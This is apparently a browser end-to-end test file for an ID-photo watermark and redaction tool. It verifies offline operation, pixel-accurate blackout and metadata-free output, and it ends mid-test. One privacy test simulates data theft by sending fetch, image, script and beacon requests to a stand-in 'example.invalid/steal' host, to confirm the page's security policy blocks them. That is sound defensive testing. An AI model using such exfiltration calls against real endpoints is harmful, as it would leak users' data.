// 證件影本用途浮水印：真的打開瀏覽器操作一遍。
//   先開預覽：npm run build，再 node scripts/preview.mjs 4354
//   再跑：    node scripts/id-watermark/e2e.mjs <privacy|pixels|messy> <chromium|firefox|webkit>
// 三組互不影響，可以同時跑，每組大約一分鐘內。紀錄寫到 RECORD_DIR（預設在系統暫存資料夾）。
// 需要 Playwright。專案沒有裝它，請另外裝在別的資料夾，再用 PLAYWRIGHT_DIR 指過去：
//   npm i playwright && npx playwright install chromium firefox webkit
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { createRequire } from "node:module";
import sharp from "sharp";
import { findLeftovers } from "../../app/id-watermark/jpeg.ts";
import { CARD, CARD_B, GPS_BYTES, SECRETS, makeFakeId } from "./fixtures.mjs";

const [group = "pixels", engine = "chromium"] = process.argv.slice(2);
const URL_ = process.env.TARGET ?? "http://127.0.0.1:4354/id-watermark";
const OUT = process.env.RECORD_DIR ?? path.join(os.tmpdir(), "id-watermark");
const PW = process.env.PLAYWRIGHT_DIR ?? process.cwd();
const { [engine]: launcher } = createRequire(path.join(PW, "x.js"))("playwright");
fs.mkdirSync(OUT, { recursive: true });

const log = [];
let failed = 0;
async function step(name, fn) {
  const t = Date.now();
  try {
    // 滑鼠動作沒有自己的時間上限，卡住時要能早點知道
    let timer;
    const late = new Promise((_, no) => { timer = setTimeout(() => no(new Error("超過 45 秒沒做完")), 45000); });
    const note = await Promise.race([fn(), late]).finally(() => clearTimeout(timer));
    log.push({ name, ok: true, ms: Date.now() - t, note });
    console.log(`✓ ${name}${typeof note === "string" ? `：${note}` : ""}`);
  } catch (e) {
    failed++;
    const alive = await pulse();
    log.push({ name, ok: false, ms: Date.now() - t, error: String(e.message).slice(0, 600), alive });
    console.log(`✗ ${name}\n    ${String(e.message).split("\n").slice(0, 4).join("\n    ")}\n    ${alive}`);
  }
}
/** 沒過時看是頁面卡死，還是瀏覽器沒在更新畫面（電腦太忙時會這樣）。同組別項也在跑，只看不關 */
async function pulse() {
  const cap = (p) => Promise.race([p.catch(() => "已關閉"), new Promise((r) => setTimeout(() => r("沒反應"), 3000))]);
  const said = [];
  for (const ctx of browser.contexts()) {
    for (const p of ctx.pages()) {
      const js = await cap(p.evaluate(() => "有反應"));
      const frame = await cap(p.evaluate(() => new Promise((r) => requestAnimationFrame(() => r("有更新")))));
      said.push(`程式${js}、畫面${frame}`);
    }
  }
  return `當時的頁面：${said.join("；") || "都關了"}`;
}

const PHONE = { viewport: { width: 390, height: 760 }, deviceScaleFactor: 2 };
const LINE_UA = "Mozilla/5.0 (Linux; Android 14; Pixel 8 Build/AP2A; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/143.0.0.0 Mobile Safari/537.36 Line/15.20.0/IAB";
const browser = await launcher.launch({ args: engine === "chromium" ? ["--mute-audio"] : [], firefoxUserPrefs: { "media.volume_scale": "0.0" } });
const errors = [];
async function open(opts = {}, { before, wait = "networkidle" } = {}) {
  const ctx = await browser.newContext({ ...PHONE, acceptDownloads: true, ...opts });
  const page = await ctx.newPage();
  page.setDefaultTimeout(15000);
  page.on("pageerror", (e) => errors.push(e.message));
  page.on("console", (m) => m.type() === "error" && !m.text().includes("example.invalid") && errors.push(m.text())); // 那是故意送、故意被擋的
  await before?.(page, ctx);
  await page.goto(URL_, { waitUntil: wait });
  return { ctx, page };
}
const file = (buffer, name = "假證件.jpg", mimeType = "image/jpeg") => ({ name, mimeType, buffer });
const choose = (page, f) => page.locator("#iw-file").setInputFiles(f);
const btn = (page, name) => page.getByRole("button", { name });
const board = (page) => page.locator(".iw-canvas");
async function fill(page, to = "測試房東", purpose = "租屋簽約") {
  await page.locator("#iw-to").fill(to);
  await page.locator("#iw-purpose").fill(purpose);
}
const next = (page) => btn(page, "下一步，遮欄位").click();
async function finish(page) {
  await btn(page, /看成品/).click();
  await page.locator(".iw-final img").waitFor({ timeout: 20000 });
}
async function save(page, name) {
  const [d] = await Promise.all([page.waitForEvent("download"), page.getByRole("link", { name: /存圖片/ }).click()]);
  const to = path.join(OUT, `${engine}-${name}.jpg`);
  await d.saveAs(to);
  return { to, name: d.suggestedFilename(), bytes: fs.readFileSync(to) };
}
async function raw(input) {
  const { data, info } = await sharp(input).removeAlpha().raw().toBuffer({ resolveWithObject: true });
  return { data, w: info.width, h: info.height };
}
/** 機密欄位是洋紅色的，數一數還看得到幾個像素、在哪裡 */
function magenta({ data, w, h }, r = { x: 0, y: 0, w, h }) {
  const b = { n: 0, l: 1e9, t: 1e9, r: -1, b: -1 };
  for (let y = Math.max(0, r.y); y < Math.min(h, r.y + r.h); y++)
    for (let x = Math.max(0, r.x); x < Math.min(w, r.x + r.w); x++) {
      const i = (y * w + x) * 3;
      if (data[i] > 150 && data[i + 2] > 120 && data[i + 1] < 130 && data[i + 2] - data[i + 1] > 60) {
        b.n++;
        if (x < b.l) b.l = x;
        if (x > b.r) b.r = x;
        if (y < b.t) b.t = y;
        if (y > b.b) b.b = y;
      }
    }
  return b;
}
/** 只看螢幕上看得到的，跟人一樣：不去讀程式內部的座標 */
async function look(page) {
  // 網站有平滑捲動，先把畫布捲到中間、等它停好，不然截圖和下筆會差一段
  await board(page).evaluate(async (el) => {
    el.scrollIntoView({ block: "center", behavior: "instant" });
    for (let y = NaN, same = 0; same < 4; ) {
      await new Promise((r) => requestAnimationFrame(r));
      const now = el.getBoundingClientRect().top;
      same = now === y ? same + 1 : 0;
      y = now;
    }
  });
  const box = await board(page).boundingBox();
  const shot = await page.screenshot({ clip: box });
  const img = await raw(shot);
  return { box, img, k: img.w / box.width, shot };
}
const COUNT = (page) => page.evaluate(() => document.querySelectorAll(".iw-canvas").length);

// ═══ 照片有沒有離開裝置 ═══════════════════════════════
async function privacy() {
  const jpg = await makeFakeId();
  const seen = [];
  let phase = "載入";
  const watch = (page, ctx) => {
    // blob: 和 data: 是這台裝置記憶體裡的東西，不會連網
    ctx.on("request", (r) => /^(blob|data|about):/.test(r.url()) || seen.push({ phase, method: r.method(), url: r.url(), type: r.resourceType(), body: r.postData()?.length ?? 0 }));
    page.on("websocket", (w) => seen.push({ phase, method: "WS", url: w.url(), type: "websocket", body: 0 }));
  };
  const { ctx, page } = await open({}, { before: watch });
  const origin = new URL(URL_).origin;
  const during = (...p) => seen.filter((r) => p.includes(r.phase));

  await step("載入時只連自己的網站和 Google 字型，沒有別人的程式", async () => {
    const hosts = [...new Set(seen.map((r) => new URL(r.url).host))].sort();
    assert.deepEqual(hosts.filter((h) => h !== new URL(URL_).host && !["fonts.googleapis.com", "fonts.gstatic.com"].includes(h)), []);
    const scripts = await page.evaluate(() => [...document.scripts].map((s) => s.src).filter(Boolean));
    assert.ok(scripts.length && scripts.every((s) => s.startsWith(origin)));
    const frames = page.frames().length;
    assert.equal(frames, 1);
    return `主機 ${hosts.join("、")}；程式 ${scripts.length} 支都是自己的`;
  });

  await step("連網時從選圖到存檔，一個請求都沒有", async () => {
    await page.waitForTimeout(800); // 等選單連結的預先載入結束
    phase = "連網操作";
    await choose(page, file(jpg));
    // 罕用字：如果用了雲端字型，打這幾個字就會連出去下載
    await fill(page, "龘犇鱻驫房東", "測試罕用字齉齾");
    await page.getByText("字太大、太淡？調一下").click();
    await page.getByRole("radio", { name: "大", exact: true }).click();
    await next(page);
    const b = await board(page).boundingBox();
    await page.mouse.move(b.x + 80, b.y + 150);
    await page.mouse.down();
    await page.mouse.move(b.x + 260, b.y + 150, { steps: 8 });
    await page.mouse.up();
    await finish(page);
    await save(page, "privacy-online");
    await page.waitForTimeout(1200);
    assert.deepEqual(during("連網操作"), []);
    return "0 個";
  });

  await step("斷網後重新選圖、改字、塗黑、存檔，全部做得完", async () => {
    phase = "斷網操作";
    await ctx.setOffline(true);
    await page.getByText("沒有網路，照樣做得完").waitFor();
    await choose(page, file(await makeFakeId({ card: CARD_B, orientation: 1 }), "第二張.jpg"));
    await btn(page, /看成品|沒有要遮的/).waitFor();
    await btn(page, /寫用途/).click();
    await fill(page, "斷網測試", "到職報到");
    await next(page);
    const b = await board(page).boundingBox();
    await page.mouse.move(b.x + 100, b.y + 120);
    await page.mouse.down();
    await page.mouse.move(b.x + 250, b.y + 122, { steps: 8 });
    await page.mouse.up();
    await finish(page);
    const s = await save(page, "privacy-offline");
    const m = await sharp(s.bytes).metadata();
    assert.deepEqual([m.width, m.height], [CARD_B.w, CARD_B.h]);
    assert.deepEqual(during("斷網操作"), []);
    return `存出 ${m.width}×${m.height}，0 個請求`;
  });

  await step("重新連上網，沒有補送任何東西；關掉頁面時也沒有", async () => {
    phase = "重新連網";
    await ctx.setOffline(false);
    await page.waitForTimeout(3000);
    const now = during("重新連網");
    const stored = await page.evaluate(async () => ({
      local: { ...localStorage }, session: { ...sessionStorage }, cookie: document.cookie,
      db: (await indexedDB.databases?.())?.length ?? 0,
      caches: "caches" in window ? (await caches.keys()).length : 0,
      sw: "serviceWorker" in navigator ? (await navigator.serviceWorker.getRegistrations()).length : 0,
    }));
    const text = JSON.stringify(stored);
    assert.ok(!/斷網測試|到職報到|龘/.test(text), text);
    assert.deepEqual([stored.db, stored.caches, stored.sw, stored.cookie], [0, 0, 0, ""]);
    phase = "離開";
    await page.goto("about:blank");
    await page.waitForTimeout(500);
    const bad = [...now, ...during("離開")].filter((r) => r.url !== "about:blank");
    assert.deepEqual(bad, []);
    return "0 個請求，瀏覽器裡也沒有留下資料";
  });

  await step("就算有程式想偷送，瀏覽器會擋下來", async () => {
    const { ctx: c2, page: p2 } = await open();
    errors.length = 0;
    const blocked = await p2.evaluate(async () => {
      const hit = [];
      document.addEventListener("securitypolicyviolation", (e) => hit.push(e.effectiveDirective));
      const to = "https://example.invalid/steal";
      await fetch(to, { method: "POST", body: "x" }).catch(() => {});
      new Image().src = `${to}.png?d=x`;
      const s = document.createElement("script");
      s.src = `${to}.js`;
      document.head.append(s);
      try { navigator.sendBeacon(to, "x"); } catch {}
      await new Promise((r) => setTimeout(r, 400));
      return hit;
    });
    errors.length = 0;
    await c2.close();
    for (const d of ["connect-src", "img-src", "script-src"]) assert.ok(blocked.some((b) => b.startsWith(d)), `${d} 沒擋：${blocked}`);
    return [...new Set(blocked)].join("、");
  });

  await step("從免費工具總頁點進來（不重新整理）也一樣擋、一樣不連網", async () => {
    const mine = [];
    const c = await browser.newContext(PHONE);
    const p = await c.newPage();
    await p.goto(`${origin}/tools`, { waitUntil: "networkidle" });
    // 總頁還沒有這張卡，借用裡面的連結走同一種換頁方式
    await p.evaluate(() => window.next.router.push("/id-watermark"));
    await p.getByRole("status").filter({ hasText: "載好了" }).waitFor();
    await p.waitForTimeout(600);
    c.on("request", (r) => mine.push(r.url()));
    const hit = await p.evaluate(async () => {
      const v = [];
      document.addEventListener("securitypolicyviolation", (e) => v.push(e.effectiveDirective));
      await fetch("https://example.invalid/x").catch(() => {});
      await new Promise((r) => setTimeout(r, 200));
      return v;
    });
    mine.length = 0;
    await choose(p, file(jpg));
    await fill(p);
    await next(p);
    await finish(p);
    await p.goBack();
    await p.goBack();
    await p.goBack();
    await p.getByRole("heading", { name: /寫上用途再給/ }).waitFor();
    await p.waitForTimeout(300);
    await p.goBack();
    await p.getByRole("heading", { name: "免費工具" }).waitFor();
    await p.waitForFunction(() => document.readyState === "complete" && !document.querySelector("meta[http-equiv='Content-Security-Policy']"));
    const own = mine.filter((u) => !/fonts\.(googleapis|gstatic)\.com/.test(u)).filter((u) => !u.startsWith(origin) && !u.startsWith("blob:"));
    await c.close();
    assert.deepEqual(own, []);
    assert.ok(hit.includes("connect-src"), `沒擋：${hit}`);
  });
  await step("離開這頁後，別頁的外站圖片照常顯示", async () => {
    const { ctx: c, page: p } = await open();
    await p.route("https://example.invalid/**", (r) => r.fulfill({ contentType: "image/svg+xml", body: '<svg xmlns="http://www.w3.org/2000/svg" width="9" height="9"/>' }));
    const load = () => p.evaluate(() => new Promise((ok) => { const i = new Image(); i.onload = () => ok(true); i.onerror = () => ok(false); i.src = "https://example.invalid/a.svg"; }));
    assert.equal(await load(), false);
    errors.length = 0;
    await p.getByRole("link", { name: "全部免費工具" }).click();
    await p.waitForURL(/\/tools$/);
    await p.getByRole("heading", { name: "免費工具" }).waitFor();
    assert.equal(await load(), true);
    await c.close();
  });
  fs.writeFileSync(path.join(OUT, `${engine}-requests.json`), JSON.stringify(seen, null, 1));
}

// ═══ 黑框有沒有對準、檔案乾不乾淨 ═════════════════════
async function dragBox(page, l, t, r, b) {
  await page.mouse.move(l, t);
  await page.mouse.down();
  await page.mouse.move((l + r) / 2, (t + b) / 2, { steps: 4 });
  await page.mouse.move(r, b, { steps: 4 });
  await page.mouse.up();
}

/** 看到洋紅就塗，塗到畫面上看不見為止 */
async function paintAway(page, brush) {
  for (let i = 0; i < 40; i++) {
    const { box, img, k } = await look(page);
    const m = magenta(img);
    if (!m.n) return i;
    const row = magenta(img, { x: 0, y: m.t, w: img.w, h: Math.max(2, Math.round(brush * k * 0.5)) });
    const y = box.y + Math.min(box.height - 2, m.t / k + brush * 0.4);
    await page.mouse.move(box.x + row.l / k, y);
    await page.mouse.down();
    await page.mouse.move(box.x + (row.l + row.r) / 2 / k, y, { steps: 3 });
    await page.mouse.move(box.x + row.r / k, y, { steps: 3 });
    await page.mouse.up();
  }
  throw new Error("塗了 40 筆還看得到");
}

/** 原照片欄位在成品上的位置，測試自己算，不用程式裡的公式 */
function where(f, card, turns) {
  let { x, y, w, h } = f;
  let W = card.w, H = card.h;
  for (let i = 0; i < turns; i++) [x, y, w, h, W, H] = [H - y - h, x, h, w, H, W];
  return { x, y, w, h, W, H };
}
function edges(img, r, pad = 12) {
  const near = { x: r.x - pad, y: r.y - pad, w: r.w + pad * 2, h: r.h + pad * 2 };
  return magenta(img, near).n;
}
/** 欄位本身每一個像素都要是黑的（JPEG 壓縮誤差以內） */
function darkest(img, r) {
  let max = 0;
  for (let y = r.y; y < r.y + r.h; y++) for (let x = r.x; x < r.x + r.w; x++) {
    const i = (y * img.w + x) * 3;
    max = Math.max(max, img.data[i], img.data[i + 1], img.data[i + 2]);
  }
  return max;
}
function cleanFile(bytes) {
  assert.deepEqual(findLeftovers(new Uint8Array(bytes)), []);
  for (const s of [...SECRETS, "Exif", "http://ns.adobe.com", "Photoshop"]) assert.ok(!bytes.includes(Buffer.from(s, "latin1")), `檔案裡有 ${s}`);
  for (const g of GPS_BYTES) assert.ok(!bytes.includes(g), "檔案裡有定位");
  let starts = 0;
  for (let i = 0; i < bytes.length - 2; i++) if (bytes[i] === 0xff && bytes[i + 1] === 0xd8 && bytes[i + 2] === 0xff) starts++;
  assert.equal(starts, 1, "檔案裡不只一張圖");
}

async function pixels() {
  const jpg = await makeFakeId();
  const { ctx, page } = await open();
  await step("手機直拍的照片會自動轉正，原尺寸輸出", async () => {
    await choose(page, file(jpg));
    await fill(page);
    await next(page);
    await finish(page);
    const s = await save(page, "pixels-plain");
    const img = await raw(s.bytes);
    assert.deepEqual([img.w, img.h], [CARD.w, CARD.h]);
    for (const f of Object.values(CARD.fields)) assert.ok(edges(img, where(f, CARD, 0)) > f.w * f.h * 0.6, "對照組：沒遮的時候要看得到洋紅");
    cleanFile(s.bytes);
    return `${img.w}×${img.h}，檔名 ${s.name}`;
  });

  await step("轉 90 度、放大後拉框，原尺寸輸出四邊都沒有露出", async () => {
    await btn(page, "回去修改").click();
    await btn(page, "轉一下").click();
    await page.getByRole("radio", { name: "拉框" }).click();
    // 每次只遮一格：看螢幕上最上面那一塊洋紅，從左上角拉到右下角，不多留
    let boxes = 0;
    for (let i = 0; i < 12; i++) {
      if (i === 1) await btn(page, "放大").click();
      if (i === 4) while (await btn(page, "縮小").isEnabled()) await btn(page, "縮小").click();
      const { box, img, k } = await look(page);
      const all = magenta(img);
      if (!all.n && i < 4) continue;
      if (!all.n) break;
      boxes++;
      // 三格在畫面上分開，先抓最左邊那一格
      let right = all.l;
      for (let x = all.l; x <= all.r; x++) if (magenta(img, { x, y: 0, w: 1, h: img.h }).n) right = x; else if (x - right > 12) break;
      const one = magenta(img, { x: all.l, y: 0, w: right - all.l + 1, h: img.h });
      await dragBox(page, box.x + one.l / k, box.y + one.t / k, box.x + (one.r + 1) / k, box.y + (one.b + 1) / k);
    }
    const seen = await look(page);
    fs.writeFileSync(path.join(OUT, `${engine}-pixels-box-preview.png`), seen.shot);
    const left = magenta(seen.img).n;
    assert.equal(left, 0, `預覽上還看得到 ${left} 個像素`);
    await finish(page);
    const s = await save(page, "pixels-box");
    const img = await raw(s.bytes);
    const note = [];
    for (const [name, f] of Object.entries(CARD.fields)) {
      const r = where(f, CARD, 1);
      assert.deepEqual([img.w, img.h], [r.W, r.H]);
      const leak = edges(img, r);
      const dark = darkest(img, r);
      note.push(`${name} 露出 ${leak}、最亮 ${dark}`);
      assert.equal(leak, 0, note.at(-1));
      assert.ok(dark <= 24, note.at(-1));
    }
    assert.equal(magenta(img).n, 0);
    cleanFile(s.bytes);
    // 左上角的藍色記號，順時針轉一次後要在右上角
    const at = (x, y) => [...img.data.subarray((y * img.w + x) * 3, (y * img.w + x) * 3 + 3)];
    const [r, , b] = at(img.w - 95, 300);
    assert.ok(b > r + 40, `方向不對 ${at(img.w - 95, 300)}`);
    return `拉了 ${boxes} 個框；${note.join("；")}`;
  });

  await step("換一張尺寸不同的照片：舊黑框不會留著，用刷子沿邊塗到看不見，輸出也乾淨", async () => {
    await choose(page, file(await makeFakeId({ card: CARD_B, orientation: 3 }), "B.jpg"));
    await btn(page, "沒有要遮的，看成品").waitFor(); // 黑框歸零
    await btn(page, "轉一下").click();
    await btn(page, "轉一下").click();
    await btn(page, "轉一下").click();
    await page.getByRole("radio", { name: "塗黑" }).click();
    await btn(page, "放大").click();
    let strokes = await paintAway(page, 26);
    while (await btn(page, "縮小").isEnabled()) await btn(page, "縮小").click();
    strokes += await paintAway(page, 26);
    const seen = await look(page);
    fs.writeFileSync(path.join(OUT, `${engine}-pixels-brush-preview.png`), seen.shot);
    await finish(page);
    const s = await save(page, "pixels-brush");
    const img = await raw(s.bytes);
    for (const [name, f] of Object.entries(CARD_B.fields)) {
      const r = where(f, CARD_B, 3);
      assert.deepEqual([img.w, img.h], [r.W, r.H]);
      const leak = edges(img, r);
      assert.equal(leak, 0, `${name} 露出 ${leak}`);
    }
    assert.equal(magenta(img).n, 0);
    cleanFile(s.bytes);
    return `塗了 ${strokes} 筆，露出 0`;
  });

  await step("預覽和成品是同一張：縮到一樣大來比", async () => {
    const small = await raw(await sharp(path.join(OUT, `${engine}-pixels-brush.jpg`)).resize({ width: 300 }).png().toBuffer());
    const p = await sharp(path.join(OUT, `${engine}-pixels-brush-preview.png`)).removeAlpha().raw().toBuffer({ resolveWithObject: true });
    // 去掉畫布四周的深藍底，只留照片
    const { width: W, height: H } = p.info;
    const bg = (x, y) => { const i = (y * W + x) * 3; return Math.abs(p.data[i] - 23) + Math.abs(p.data[i + 1] - 48) + Math.abs(p.data[i + 2] - 94) < 12; };
    let l = 4, t = 4, r = W - 5, b = H - 5; // 截圖邊緣可能多切到一像素的頁面底色，往內縮再找
    while (bg(l, H >> 1)) l++;
    while (bg(r, H >> 1)) r--;
    while (bg(W >> 1, t)) t++;
    while (bg(W >> 1, b)) b--;
    const seen = await raw(await sharp(p.data, { raw: { width: W, height: H, channels: 3 } }).extract({ left: l, top: t, width: r - l + 1, height: b - t + 1 }).resize(small.w, small.h, { fit: "fill" }).png().toBuffer());
    let d = 0;
    for (let i = 0; i < small.data.length; i++) d += Math.abs(small.data[i] - seen.data[i]);
    d /= small.data.length;
    assert.ok(d < 7, `平均差 ${d.toFixed(2)}`);
    return `平均每個顏色差 ${d.toFixed(2)}（滿分 255）`;
  });

  await step("成品放大檢查：看到的就是那個檔案", async () => {
    await btn(page, "放大檢查").click();
    const size = await page.locator(".iw-final").evaluate((e) => [e.scrollWidth, e.clientWidth, e.scrollHeight, e.clientHeight]);
    assert.ok(size[0] > size[1] * 2, String(size));
    return `可以捲動 ${size[0]}×${size[2]}`;
  });
  await ctx.close();

  if (engine === "chromium") {
    await step("真的用兩根手指：放大、塗、放開，輸出一樣對準", async () => {
      const { ctx: c, page: p } = await open({ hasTouch: true, isMobile: true, deviceScaleFactor: 2.625 });
      const cdp = await c.newCDPSession(p);
      const touch = (type, pts) => cdp.send("Input.dispatchTouchEvent", { type, touchPoints: pts.map(([x, y], id) => ({ x, y, id, radiusX: 8, radiusY: 8, force: 1 })) });
      await choose(p, file(await makeFakeId({ card: CARD_B, orientation: 1 }), "B.jpg"));
      await fill(p);
      await next(p);
      await p.waitForTimeout(150);
      const b = await board(p).boundingBox();
      const cx = b.x + b.width * 0.6, cy = b.y + b.height * 0.5;
      // 第一根先放下、滑一點點，第二根才來：剛才那一筆不能留下
      await touch("touchStart", [[cx - 30, cy]]);
      await touch("touchMove", [[cx - 34, cy]]);
      await touch("touchStart", [[cx - 34, cy], [cx + 30, cy]]);
      for (let i = 1; i <= 6; i++) await touch("touchMove", [[cx - 34 - i * 8, cy], [cx + 30 + i * 8, cy]]);
      await touch("touchEnd", [[cx - 82, cy]]);
      await touch("touchMove", [[cx - 60, cy + 40]]); // 剩一根手指在動，不能突然開始塗
      await touch("touchEnd", []);
      assert.ok(await btn(p, "縮小").isEnabled(), "沒有放大");
      assert.ok(await btn(p, "復原").isDisabled(), "縮放時誤塗了");
      for (let i = 0; i < 40; i++) {
        const { box, img, k } = await look(p);
        const m = magenta(img);
        if (!m.n) break;
        const y = box.y + m.t / k + 10;
        const row = magenta(img, { x: 0, y: m.t, w: img.w, h: 20 });
        const x0 = box.x + row.l / k, x1 = box.x + row.r / k;
        await touch("touchStart", [[x0, y]]);
        for (let s = 1; s <= 5; s++) await touch("touchMove", [[x0 + ((x1 - x0) * s) / 5, y]]);
        if (i === 0) await p.screenshot({ path: path.join(OUT, "chromium-loupe.png") });
        await touch("touchEnd", []);
      }
      while (await btn(p, "縮小").isEnabled()) await btn(p, "縮小").click();
      await paintAway(p, 26);
      await finish(p);
      const s = await save(p, "pixels-touch");
      const img = await raw(s.bytes);
      await c.close();
      assert.equal(magenta(img).n, 0);
      cleanFile(s.bytes);
    });
  }

  await step("很大的照片會縮到手機放得下，很小的會放大，都存得出來", async () => {
    const { ctx: c, page: p } = await open();
    const note = [];
    for (const [w, h] of [[8064, 6048], [300, 190], [5000, 400]]) {
      const buf = await sharp({ create: { width: w, height: h, channels: 3, background: "#C9D6E2" } }).jpeg().toBuffer();
      await choose(p, file(buf, `${w}.jpg`));
      await p.waitForTimeout(50);
      await p.waitForFunction(() => !document.querySelector("[inert]"));
      if (await p.locator("#iw-to").isVisible().catch(() => false) || (await p.locator("#iw-to").waitFor({ timeout: 8000 }).then(() => true, () => false))) {
        await fill(p);
        await next(p);
      }
      await btn(p, /看成品/).waitFor();
      await finish(p);
      const m = await sharp((await save(p, `size-${w}`)).bytes).metadata();
      note.push(`${w}×${h}→${m.width}×${m.height}`);
      assert.ok(Math.abs(m.width / m.height - w / h) / (w / h) < 0.01 && m.width * m.height <= 16777216);
      await btn(p, /寫用途/).click();
    }
    await c.close();
    return note.join("、");
  });
}

// ═══ 亂用一通 ═════════════════════════════════════════
async function messy() {
  const jpg = await makeFakeId({ card: CARD_B, orientation: 1 });
  const start = (p) => p.getByRole("heading", { name: /寫上用途再給/ });

  const jobs = [
    ["上一頁、下一頁：退回去再前進，東西都還在", async () => {
      const { ctx, page: p } = await open();
      await choose(p, file(jpg));
      await fill(p, "上一頁測試");
      await next(p);
      const b = await board(p).boundingBox();
      await dragBox(p, b.x + 60, b.y + 100, b.x + 200, b.y + 101);
      await finish(p);
      await p.goBack();
      await btn(p, "做好了，看成品").waitFor();
      await p.goBack();
      assert.equal(await p.locator("#iw-to").inputValue(), "上一頁測試");
      await p.goBack();
      await start(p).waitFor();
      await btn(p, "繼續弄剛才那張").waitFor();
      await p.goForward();
      await p.goForward();
      await btn(p, "復原").waitFor();
      assert.ok(await btn(p, "復原").isEnabled());
      await p.goForward();
      await p.locator(".iw-final img").waitFor();
      // 從第 3 步直接跳第 1 步，再一路按到底
      await btn(p, /寫用途/).click();
      await p.locator("#iw-to").waitFor();
      await btn(p, /存下來/).click();
      await p.locator(".iw-final img").waitFor();
      await ctx.close();
    }],
    ["重新整理：回到開頭，說清楚照片沒留著", async () => {
      const { ctx, page: p } = await open();
      p.on("dialog", (d) => d.accept());
      await choose(p, file(jpg));
      await fill(p);
      await next(p);
      await p.reload({ waitUntil: "networkidle" });
      await start(p).waitFor();
      await p.getByText("剛才的照片沒有留著").waitFor();
      assert.ok(!(await p.evaluate(() => location.hash)));
      await choose(p, file(jpg));
      await p.locator("#iw-to").waitFor();
      assert.equal(await p.locator("#iw-to").inputValue(), "");
      await ctx.close();
    }],
    ["做到一半點站內連結：先問一聲，取消就留下來，照片還在", async () => {
      const { ctx, page: p } = await open();
      const said = [];
      let answer = false;
      p.on("dialog", (d) => { said.push(d.message()); return answer ? d.accept() : d.dismiss(); });
      await choose(p, file(jpg));
      await fill(p);
      await p.getByRole("link", { name: "全部免費工具" }).click();
      await p.waitForTimeout(300);
      assert.equal(said.length, 1);
      assert.equal(await p.locator("#iw-to").inputValue(), "測試房東");
      answer = true;
      await p.getByRole("link", { name: "全部免費工具" }).click();
      await p.waitForURL(/\/tools$/);
      await ctx.close();
    }],
    ["照片還在打開時就改字：新照片照樣換上，不會留著舊的", async () => {
      const { ctx, page: p } = await open();
      await choose(p, file(jpg));
      await fill(p);
      // 換成大很多、方向也不同的一張，不等它打開就改字
      await choose(p, file(await makeFakeId()));
      await p.locator("#iw-to").fill("邊開邊改");
      await p.waitForFunction(() => !document.querySelector("[inert]"));
      await next(p);
      await finish(p);
      const m = await p.locator(".iw-final img").evaluate((i) => [i.naturalWidth, i.naturalHeight]);
      assert.deepEqual(m, [CARD.w, CARD.h]);
      // 按了回上一步，換頁還沒完成就馬上換照片
      await btn(p, /寫用途/).click();
      await choose(p, file(jpg));
      await p.waitForTimeout(100);
      await p.waitForFunction(() => !document.querySelector("[inert]"));
      if (await p.locator("#iw-to").isVisible()) await next(p);
      await finish(p);
      assert.deepEqual(await p.locator(".iw-final img").evaluate((i) => [i.naturalWidth, i.naturalHeight]), [CARD_B.w, CARD_B.h]);
      await ctx.close();
    }],
    ["連點：看成品、下一步、轉向連按，不會跳兩頁或卡住", async () => {
      const { ctx, page: p } = await open();
      await choose(p, file(jpg));
      await fill(p);
      await btn(p, "下一步，遮欄位").dblclick();
      await btn(p, /看成品/).waitFor();
      for (let i = 0; i < 9; i++) await btn(p, "轉一下").click({ delay: 0 });
      await p.evaluate(() => { const b = [...document.querySelectorAll("button")].find((x) => /看成品/.test(x.textContent)); for (let i = 0; i < 5; i++) b.click(); });
      await p.locator(".iw-final img").waitFor();
      const m = await p.locator(".iw-final img").evaluate((i) => [i.naturalWidth, i.naturalHeight]);
      assert.deepEqual(m, [CARD_B.h, CARD_B.w]); // 轉 9 次等於轉 1 次
      await p.goBack();
      await btn(p, /看成品/).waitFor();
      await ctx.close();
    }],
    ["成品頁連點「寫用途」：只退到寫用途，不會退出這一頁", async () => {
      const { ctx, page: p } = await open();
      await choose(p, file(jpg));
      await fill(p);
      await next(p);
      await finish(p);
      await btn(p, /寫用途/).evaluate((b) => { b.click(); b.click(); b.click(); });
      await p.locator("#iw-to").waitFor();
      await p.waitForTimeout(400);
      assert.equal(await p.evaluate(() => location.hash), "#text");
      assert.equal(await p.locator("#iw-to").inputValue(), "測試房東");
      await ctx.close();
    }],
    ["新照片還在打開、或剛打開正要換頁時按清掉：兩張都不留", async () => {
      for (const when of ["還在打開", "正要換頁"]) {
        const { ctx, page: p } = await open();
        await choose(p, file(jpg));
        await fill(p);
        await next(p);
        await finish(p);
        // 在頁面裡面一口氣做完，時機才準
        await p.evaluate(([b64, when]) => {
          const clear = () => [...document.querySelectorAll("button")].find((b) => b.textContent.includes("清掉")).click();
          if (when === "正要換頁") {
            const real = history.go;
            history.go = function (n) { history.go = real; real.call(history, n); clear(); window.pressed = true; };
          }
          const bag = new DataTransfer();
          bag.items.add(new File([Uint8Array.from(atob(b64), (c) => c.charCodeAt(0))], "a.jpg", { type: "image/jpeg" }));
          const input = document.getElementById("iw-file");
          input.files = bag.files;
          input.dispatchEvent(new Event("change", { bubbles: true }));
          if (when === "還在打開") { clear(); window.pressed = true; }
        }, [jpg.toString("base64"), when]);
        await p.waitForFunction(() => window.pressed);
        await start(p).waitFor();
        await p.waitForTimeout(2000);
        assert.ok(await start(p).isVisible(), when);
        assert.ok(!(await p.evaluate(() => location.hash)), when);
        assert.equal(await p.locator("canvas").count(), 0, when);
        await ctx.close();
      }
    }],
    ["做到一半按上一頁：不會自己又跳到成品", async () => {
      const { ctx, page: p } = await open();
      await choose(p, file(await makeFakeId()));
      await fill(p);
      await next(p);
      await p.evaluate(() => { [...document.querySelectorAll("button")].find((x) => /看成品/.test(x.textContent)).click(); history.back(); });
      await p.locator("#iw-to").waitFor();
      await p.waitForTimeout(2500);
      assert.ok(await p.locator("#iw-to").isVisible());
      assert.equal(await p.locator(".iw-final").count(), 0);
      await ctx.close();
    }],
    ["沒填、只打空白、太長：說清楚缺什麼，不會放行", async () => {
      const { ctx, page: p } = await open();
      await choose(p, file(jpg));
      await next(p);
      await p.getByText("「交給誰」還沒填").waitFor();
      assert.equal(await p.evaluate(() => document.activeElement.id), "iw-to");
      await fill(p, "　 　", "租屋");
      await next(p);
      await p.getByText("「交給誰」還沒填").waitFor();
      await fill(p, "超長".repeat(400), "租屋");
      await next(p);
      await p.getByText("最多 30 個字，現在 800 個").waitFor();
      await btn(p, /存下來/).click();
      await p.getByText("最多 30 個字").waitFor();
      await fill(p, "王房東", "租屋");
